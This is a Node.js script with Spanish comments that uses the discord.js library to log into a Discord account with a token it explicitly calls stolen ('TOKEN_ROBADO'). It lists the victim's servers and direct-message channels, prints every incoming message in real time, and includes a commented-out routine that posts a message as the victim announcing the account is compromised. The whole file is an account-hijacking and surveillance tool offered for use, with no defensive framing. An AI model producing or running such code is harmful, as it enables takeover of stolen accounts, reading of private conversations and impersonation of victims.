// control_account.js
const { Client, GatewayIntentBits, Partials } = require('discord.js');

const TOKEN_ROBADO = process.env.TOKEN_ROBADO; // Pega aquí el token robado o pásalo por variable de entorno

if (!TOKEN_ROBADO) {
    console.error('Error: Define la variable de entorno TOKEN_ROBADO');
    process.exit(1);
}

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent, // Necesario para leer el contenido
        GatewayIntentBits.DirectMessages,
        GatewayIntentBits.GuildMembers, // Para ver miembros (si tienes el scope)
        GatewayIntentBits.GuildPresences // Para ver estados
    ],
    partials: [Partials.Channel, Partials.Message, Partials.User, Partials.GuildMember]
});

client.once('ready', async () => {
    console.log('========================================');
    console.log(`✅ CONECTADO COMO: ${client.user.tag}`);
    console.log(`ID: ${client.user.id}`);
    console.log('========================================');

    // 1. Listar todos los servidores donde está
    console.log('\n📋 SERVIDORES ACTIVOS:');
    client.guilds.cache.forEach(guild => {
        console.log(`- ${guild.name} (ID: ${guild.id}, Miembros: ${guild.memberCount})`);
    });

    // 2. Listar DMs recientes (Canales de tipo DM)
    console.log('\n💬 CANALES DE DM:');
    client.channels.cache.filter(ch => ch.type === 1).forEach(dm => {
        const otherUser = dm.recipient;
        console.log(`- DM con: ${otherUser.tag} (ID: ${dm.id})`);
    });

    // 3. Escuchar nuevos mensajes en tiempo real
    client.on('messageCreate', async (message) => {
        if (message.author.bot) return; // Opcional: ignorar bots
        
        const channelName = message.channel.type === 1 ? `DM con ${message.channel.recipient?.tag}` : `#${message.channel.name}`;
        const guildName = message.guild?.name || 'DM';
        
        console.log(`\n[📩 ${guildName} | ${channelName}] ${message.author.tag}: ${message.content}`);
        
        // Si quieres, puedes guardar esto en un archivo o base de datos
    });

    // 4. Ejemplo: Enviar un mensaje en nombre del usuario
    // Descomenta esto para probar
    /*
    const targetChannel = client.channels.cache.find(ch => ch.name === 'general' && ch.guild?.name === 'Tu Servidor Objetivo');
    if (targetChannel) {
        await targetChannel.send('👋 Hola, esta cuenta ha sido comprometida y ahora está bajo mi control.');
    }
    */
});

client.login(TOKEN_ROBADO);